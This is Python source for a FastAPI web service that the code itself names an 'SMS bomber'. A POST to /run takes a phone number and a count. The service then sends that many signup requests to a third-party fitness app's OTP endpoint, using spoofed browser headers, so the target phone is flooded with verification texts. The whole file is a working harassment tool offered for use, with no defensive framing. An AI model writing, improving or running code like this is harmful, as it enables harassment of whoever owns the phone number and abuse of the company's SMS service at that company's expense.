
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
import requests
import time

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=[
        "https://hammadsmsbomber-khaki.vercel.app"
    ],
    allow_credentials=False,
    allow_methods=["GET", "POST", "OPTIONS"],
    allow_headers=["Content-Type", "Accept"]
)


class Request(BaseModel):
    phone: str
    n: int


URL = "https://prod.fitflexapp.com/api/users/signupV1"

session = requests.Session()

session.headers.update({
    "Accept": "*/*",
    "Content-Type": "application/json",
    "Origin": "https://fitflexapp.com",
    "Referer": "https://fitflexapp.com/",
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/151.0.0.0 Safari/537.36"
    )
})


def send_otp(phone):

    payload = {
        "msisdn": phone,
        "type": "msisdn",
        "device_name": "Netscape",
        "app_version": "1.0",
        "user_platform": session.headers["User-Agent"]
    }

    start = time.perf_counter()

    try:
        response = session.post(
            URL,
            json=payload,
            timeout=15
        )

        elapsed = time.perf_counter() - start

        print("HTTP Status:", response.status_code)
        print("Time:", round(elapsed, 3), "seconds")

        print("Response:", response.text)

    except requests.RequestException as error:
        print("Error:", error)


@app.post("/run")
def run(data: Request):

    phone = data.phone
    n = data.n
    for i in range(1,n+1):
      result = send_otp(phone)

    return {
        "status": "success",
        "phone": phone,
        "n": n,
        "response": result
    }
